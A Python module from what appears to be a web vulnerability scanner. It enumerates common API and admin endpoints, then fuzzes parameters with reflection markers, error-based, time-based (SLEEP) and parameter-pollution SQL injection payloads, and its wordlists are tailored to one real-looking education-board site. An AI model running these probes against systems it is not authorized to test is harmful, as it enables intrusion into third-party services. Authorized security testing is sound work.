"""URL-only endpoint + parameter enumeration and param-level fuzzing.

Two passes:
  1. endpoint_enum  — brute 150 common api/admin/report paths
  2. param_fuzz     — for every endpoint returning 200, try 200 param
                      names with reflection/sql/time/hpp probes

Everything found folds into ctx.links so the 415-class sweep
runs against the expanded surface.
"""
from __future__ import annotations

import asyncio
import random
import re
import string
from urllib.parse import urljoin, urlparse, urlunparse

from .ctx import Context
from .payloads import DB_ERRORS

# ── wordlists ─────────────────────────────────────────────────────

ENDPOINT_WL = (
    # api surfaces
    "api", "api/", "api/v1", "api/v2", "api/v3", "api/v1/", "api/v2/",
    "api/users", "api/user", "api/auth", "api/login", "api/register",
    "api/search", "api/query", "api/list", "api/report", "api/export",
    "api/admin", "api/internal", "api/status", "api/health",
    "v1", "v2", "v3", "rest", "rest/v1", "rest/v2", "rpc",
    "graphql", "graphql/query", "jsonrpc", "soap",
    # admin / management
    "admin", "admin/", "admin/login", "admin/dashboard", "admin/users",
    "administrator", "administrator/", "manage", "management",
    "dashboard", "panel", "console", "backend", "staff",
    "login", "signin", "auth/login", "authenticate", "sso",
    "auth", "auth/callback", "oauth/token", "oauth/authorize",
    # common app paths
    "search", "query", "find", "lookup", "browse",
    "report", "reports", "report/list", "reports/list",
    "list", "list/all", "all", "export", "download", "upload",
    "user", "users", "account", "profile", "settings", "config",
    "file", "files", "document", "docs", "media", "image", "images",
    "get", "get/list", "data", "data/query", "data/search",
    "portal", "home", "index", "main", "web", "app",
    # report-style endpoints (cbse-shaped)
    "AffiliatedList", "AffiliatedList/ListOfSchdirReport",
    "SARAS/AffiliatedList/ListOfSchdirReport", "SARAS/AffiliatedList",
    "ListOfSchdirReport", "List", "ListReport", "SchdirReport",
    "Report", "Search", "Query", "GetList", "ShowReport",
    # status / debug
    "status", "health", "healthz", "info", "version", "metrics",
    "debug", "trace", "actuator", "actuator/health", "actuator/env",
)

PARAM_WL = (
    # id-shaped
    "id", "Id", "ID", "ids", "user", "User", "userid", "user_id", "uid",
    "account", "accountid", "account_id", "acct", "customer", "customerid",
    "order", "orderid", "order_id", "item", "itemid", "item_id",
    "product", "productid", "product_id", "article", "articleid",
    "post", "postid", "page", "pageid", "page_id", "doc", "docid",
    "file", "fileid", "file_id", "attachment", "attachmentid",
    "record", "recordid", "row", "rowid", "row_id",
    "ref", "reference", "referenceid", "refid",
    "key", "keyid", "token", "session", "sessionid",
    # cbse-shaped param
    "RegiAffNo", "regiaffno", "regi_aff_no", "RegiAff",
    "AffNo", "AffiliationNo", "SchCode", "SchoolCode",
    "MainRadioValue", "RadioValue", "keyword", "Keyword",
    # search-shaped
    "q", "Q", "query", "Query", "search", "Search", "term", "Term",
    "keyword", "keywords", "kw", "text", "s", "sSearch",
    "name", "Name", "title", "Title", "filter", "Filter",
    # number / page-shaped
    "page", "Page", "p", "P", "offset", "Offset", "start", "Start",
    "limit", "Limit", "count", "Count", "size", "Size", "per_page",
    "sort", "Sort", "order", "Order", "sortby", "SortBy",
    # url-shaped
    "url", "Url", "URL", "uri", "Uri", "link", "Link",
    "src", "Src", "source", "Source", "target", "Target",
    "dest", "Dest", "destination", "Destination",
    "redirect", "Redirect", "redirect_uri", "RedirectUri",
    "next", "Next", "return", "Return", "returnurl", "ReturnUrl",
    "continue", "Continue", "callback", "Callback",
    "webhook", "Webhook", "image", "Image", "img", "Img",
    "path", "Path", "file", "File", "filename", "FileName",
    "host", "Host", "domain", "Domain", "site", "Site",
    # action-shaped
    "action", "Action", "cmd", "Cmd", "command", "Command",
    "do", "Do", "op", "Op", "operation", "Operation",
    "mode", "Mode", "type", "Type", "method", "Method",
    "format", "Format", "output", "Output", "view", "View",
    "lang", "Lang", "locale", "Locale", "template", "Template",
)

# ── probe values ──────────────────────────────────────────────────

def _mark(n: int = 6) -> str:
    return "kln" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


async def _endpoint_probe(ctx: Context, url: str) -> None:
    r = await ctx.c.get(url, follow=False)
    if not r:
        return
    if r.status_code in (200, 201, 302, 401, 403):
        body_ok = r.status_code in (401, 403) or (r.status_code in (200, 201) and len(r.text) > 30)
        redirect_ok = r.status_code == 302 and "location" in r.headers
        if body_ok or redirect_ok:
            if str(r.url) not in ctx.links:
                ctx.links.append(str(r.url))


async def endpoint_enum(ctx: Context, wl: tuple[str, ...] = ENDPOINT_WL) -> int:
    """Brute common endpoint paths from each known root. Returns count found."""
    before = len(ctx.links)
    sem = asyncio.Semaphore(10)

    async def _one(root: str, path: str) -> None:
        async with sem:
            url = urljoin(root.rstrip("/") + "/", path.lstrip("/"))
            await _endpoint_probe(ctx, url)

    tasks: list = []
    for root in list(ctx.host_roots):
        for path in wl:
            tasks.append(_one(root, path))
    if tasks:
        await asyncio.gather(*tasks)
    return len(ctx.links) - before


async def _param_probe(ctx: Context, endpoint: str, param: str) -> None:
    marker = _mark()
    base_url = endpoint
    parsed = urlparse(base_url)
    query_sep = "&" if parsed.query else "?"
    probe_url = f"{base_url}{query_sep}{param}={marker}"

    base = await ctx.c.get(base_url, follow=False)
    r = await ctx.c.get(probe_url, follow=False)
    if not r or not base:
        return

    # 1. reflection check
    if marker in r.text and marker not in (base.text or ""):
        ctx.finding(
            16, "medium",
            f"param {param} reflected on {parsed.path or '/'}",
            url=probe_url, response=r.text[:200],
            remediation="context-aware output encoding",
        )
        ctx.finding(
            1, "info", f"discovered param {param} on {parsed.path or '/'}",
            url=probe_url, confidence="tentative",
        )
        return

    # 2. SQL error
    sql_probe = f"{base_url}{query_sep}{param}='"
    rs = await ctx.c.get(sql_probe, follow=False)
    if rs:
        m = DB_ERRORS.search(rs.text)
        if m and m.group(0) not in (base.text or ""):
            ctx.finding(
                3, "high",
                f"sql error on {param}: {m.group(0)[:80]}",
                url=sql_probe, response=rs.text[:300],
                remediation="parameterized queries",
            )
            ctx.finding(1, "high", f"sql injection candidate on {param}", url=sql_probe)
            return

    # 3. HPP
    hpp_probe = f"{base_url}{query_sep}{param}={marker}&{param}=1 OR 1=1"
    rh = await ctx.c.get(hpp_probe, follow=False)
    if rh and base:
        base_len = len(base.text)
        if rh.status_code == 200 and abs(len(rh.text) - base_len) > max(500, base_len // 4):
            ctx.finding(
                1, "high",
                f"hpp sql injection: duplicated {param} changed response "
                f"{len(rh.text) - base_len:+d} bytes",
                url=hpp_probe, response=rh.text[:300],
                remediation="reject duplicate params; parameterize queries",
            )
            return
        m = DB_ERRORS.search(rh.text)
        if m and m.group(0) not in (base.text or ""):
            ctx.finding(
                3, "high",
                f"hpp sql error on {param}: {m.group(0)[:80]}",
                url=hpp_probe, response=rh.text[:300],
            )
            ctx.finding(1, "high", f"hpp sql injection on {param}", url=hpp_probe)
            return

    # 4. time-based
    import time
    t0 = time.monotonic()
    rt = await ctx.c.get(f"{base_url}{query_sep}{param}=' AND SLEEP(3)-- -", follow=False)
    if rt and rt.elapsed - base.elapsed >= 2.5:
        ctx.finding(
            2, "high",
            f"time delta {rt.elapsed - base.elapsed:.1f}s on {param} with sleep probe",
            url=rt.url, confidence="firm",
        )


async def _is_soft(ctx: Context, url: str) -> bool:
    """True if url returns a soft-404 shell."""
    import secrets, string as _s
    token = "".join(secrets.choice(_s.ascii_lowercase) for _ in range(24))
    probe = url.rstrip("/") + "/" + token
    r = await ctx.c.get(probe, follow=False)
    if not r or r.status_code != 200:
        return False
    return "404 - not found" in r.text.lower() or "page not found" in r.text.lower()


async def param_fuzz(
    ctx: Context,
    endpoints: list[str] | None = None,
    wl: tuple[str, ...] = PARAM_WL,
    max_endpoints: int = 12,
    max_params: int = 60,
) -> int:
    """Bounded param fuzzer with soft-404 gate and GET+POST probes."""
    if endpoints is None:
        roots = {urlparse(r).netloc for r in ctx.host_roots}
        endpoints = []
        for u in ctx.links:
            pu = urlparse(u)
            if pu.netloc not in roots:
                continue
            if not pu.path or pu.path in ("", "/"):
                continue
            if re.search(r"\.(?:css|js|jpg|jpeg|png|gif|svg|woff2?|ttf|otf|ico|map|pdf|zip)$",
                         pu.path, re.I):
                continue
            endpoints.append(u)
        endpoints = list(dict.fromkeys(endpoints))[:max_endpoints]

    wl = wl[:max_params]

    # soft-404 gate on every endpoint
    real_eps: list[str] = []
    for ep in endpoints:
        if await _is_soft(ctx, ep):
            continue
        base = await ctx.c.get(ep, follow=False)
        if base and base.status_code in (200, 201) and len(base.text) > 200:
            real_eps.append(ep)
    endpoints = real_eps

    total = len(endpoints) * len(wl) * 2
    if total == 0:
        return 0
    done = 0
    lock = asyncio.Lock()
    sem = asyncio.Semaphore(6)
    probes = 0

    async def _progress(n: int = 1) -> None:
        nonlocal done
        async with lock:
            done += n
            if done % 100 == 0 or done >= total:
                print(f"  fuzz: {done}/{total} probes  findings={len(ctx.findings)}")

    async def _one(endpoint: str) -> None:
        nonlocal probes
        base = await ctx.c.get(endpoint, follow=False)
        if not base or base.status_code not in (200, 201):
            return
        base_text = base.text
        base_len = len(base_text)
        base_elapsed = base.elapsed
        sep = "&" if "?" in endpoint else "?"

        for param in wl:
            async with sem:
                # GET probe 1: sql error
                sql_url = f"{endpoint}{sep}{param}=1%27"
                r1 = await ctx.c.get(sql_url, follow=False)
                if r1:
                    m = DB_ERRORS.search(r1.text)
                    if m and m.group(0) not in base_text:
                        ctx.finding(
                            3, "high",
                            f"sql error on {param}: {m.group(0)[:80]}",
                            url=sql_url, response=r1.text[:300],
                            remediation="parameterized queries",
                        )
                        ctx.finding(1, "high", f"sql injection candidate on {param}", url=sql_url)
                probes += 1
                await _progress()

                # GET probe 2: HPP
                hpp_url = f"{endpoint}{sep}{param}=1&{param}=1 OR 1=1"
                r2 = await ctx.c.get(hpp_url, follow=False)
                if r2 and r2.status_code == 200:
                    delta = len(r2.text) - base_len
                    if abs(delta) > max(500, base_len // 4):
                        ctx.finding(
                            1, "high",
                            f"hpp sql injection: duplicated {param} changed response {delta:+d} bytes",
                            url=hpp_url, response=r2.text[:300],
                            remediation="reject duplicate params; parameterize queries",
                        )
                    else:
                        m2 = DB_ERRORS.search(r2.text)
                        if m2 and m2.group(0) not in base_text:
                            ctx.finding(
                                3, "high",
                                f"hpp sql error on {param}: {m2.group(0)[:80]}",
                                url=hpp_url, response=r2.text[:300],
                            )
                            ctx.finding(1, "high", f"hpp sql injection on {param}", url=hpp_url)
                probes += 1
                await _progress()

                # POST probe — for search forms that only respond to form submits
                try:
                    rp = await ctx.c.post(
                        endpoint,
                        data={param: "1 OR 1=1", "MainRadioValue": "Keyword_wise"},
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        follow=False,
                    )
                    if rp and rp.status_code == 200:
                        if abs(len(rp.text) - base_len) > max(1000, base_len // 3):
                            ctx.finding(
                                1, "high",
                                f"post {param} changed response {len(rp.text) - base_len:+d} bytes",
                                url=str(rp.url), response=rp.text[:300],
                            )
                        mp = DB_ERRORS.search(rp.text)
                        if mp and mp.group(0) not in base_text:
                            ctx.finding(
                                3, "high",
                                f"post sql error on {param}: {mp.group(0)[:80]}",
                                url=str(rp.url), response=rp.text[:300],
                            )
                            ctx.finding(1, "high", f"post sql injection on {param}", url=str(rp.url))
                except Exception:
                    pass
                await _progress(0)

    await asyncio.gather(*[_one(e) for e in endpoints])
    return probes

async def run(ctx: Context) -> None:
    """Full fuzzer pass: endpoint enum, then param fuzz."""
    found_eps = await endpoint_enum(ctx)
    if found_eps:
        ctx.notes["fuzz_endpoints"] = found_eps
    probes = await param_fuzz(ctx)
    ctx.notes["fuzz_probes"] = probes
